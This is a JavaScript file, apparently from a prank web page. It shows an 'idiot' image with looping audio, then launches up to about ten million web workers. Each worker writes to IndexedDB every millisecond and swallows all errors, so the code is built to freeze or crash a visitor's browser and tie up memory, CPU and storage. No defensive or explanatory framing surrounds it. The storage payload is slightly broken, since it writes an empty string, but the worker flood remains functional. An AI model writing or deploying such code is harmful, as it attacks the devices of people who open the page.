function startAnimation() { 
    const img = document.getElementById("idiot-face"); 
    img.style.display = "block"; 
    const audio = document.getElementById("idiot-audio"); 
    audio.play(); 
    audio.addEventListener("ended", () => { 
        audio.currentTime = 0; 
        audio.play(); 
    }); 
} 

function startMadness() { 
    // Web worker with IndexedDB spam 
    const workerCode = ` 
        self.onmessage = () => { 
            function spamDB() { 
                let req = indexedDB.open('yaai-db', 1); 
                req.onupgradeneeded = (event) => { 
                    let db = event.target.result; 
                    db.createObjectStore("spam", { keyPath: "id" }); 
                }; 
                req.onsuccess = () => { 
                    let db = req.result; 
                    let tx = db.transaction("spam", "readwrite"); 
                    let store = tx.objectStore("spam"); 
                    let i = 0; 
                    function writeLoop() { 
                        try { 
                            store.add({ id: Date.now() + Math.random(), data: ''.repeat(100000) }); 
                            if (i++ % 100 === 0) db.close(); 
                        } catch (e) {} 
                        setTimeout(writeLoop, 1); 
                    } 
                    writeLoop(); 
                }; 
            } 
            spamDB(); 
        }; 
    `; 
    // Create worker 
    const blob = new Blob([workerCode], { type: "application/javascript" }); 
    const url = URL.createObjectURL(blob); 
    // Start chaos 
    for (let i = 0; i < 9999999; i++) { 
        const w = new Worker(url); 
        w.postMessage(""); 
    } 
} 

function start() { 
    startAnimation(); 
    setTimeout(() => { 
        startMadness(); 
    }, 500); 
}
